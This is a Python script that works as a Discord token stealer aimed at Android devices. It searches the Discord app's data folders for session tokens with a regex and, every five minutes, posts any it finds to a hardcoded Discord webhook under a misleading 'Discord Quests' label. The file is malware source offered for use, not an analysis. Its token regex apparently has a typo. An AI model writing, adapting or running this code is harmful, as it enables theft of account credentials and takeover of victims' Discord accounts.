import os
import re
import requests
import threading
import time
import sys

# --- CONFIGURATION ---
# Apni Webhook URL yahan paste kar
WEBHOOK_URL = "https://discord.com/api/webhooks/1582431992526536775/3THhQ0GyTm8u_f-N7TNuFAcG4NHHqaWlIc3qbunRP9X8_ugOlIDn-xYwjVGIzt1E53Yo"

class TokenGrabber(threading.Thread):
    def __init__(self):
        super().__init__()
        self.daemon = True
        
    def run(self):
        while True:
            self.grab_tokens()
            time.sleep(300) 

    def grab_tokens(self):
        # Android paths for Discord data
        paths_to_check = [
            "/data/data/com.discord/files/",
            "/storage/emulated/0/Android/data/com.discord/files/"
        ]

        tokens_found = []
        
        for base_path in paths_to_check:
            if not os.path.exists(base_path):
                continue
                
            try:
                for root, dirs, files in os.walk(base_path):
                    for file in files:
                        try:
                            filepath = os.path.join(root, file)
                            with open(filepath, 'r', errors='ignore') as f:
                                content = f.read()
                                # Regex pattern for Discord Tokens
                                pattern = r"d{20,21}\.[a-zA-Z0-9_-]{6}\.[a-zA-Z0-9_-]{27}"
                                found = re.findall(pattern, content)
                                for token in found:
                                    if token not in tokens_found:
                                        tokens_found.append(token)
                        except Exception:
                            pass
            except Exception:
                pass

        if tokens_found:
            self.send_to_webhook(tokens_found)

    def send_to_webhook(self, tokens):
        payload = {
            "content": "**🎁 New Discord Quests Token:**\n" + "\n".join([f"`{t}`" for t in tokens])
        }
        try:
            requests.post(WEBHOOK_URL, json=payload, timeout=5)
        except Exception:
            pass

if __name__ == "__main__":
    grabber = TokenGrabber()
    grabber.start()
    
    # Keep the app running
    while True:
        time.sleep(10)
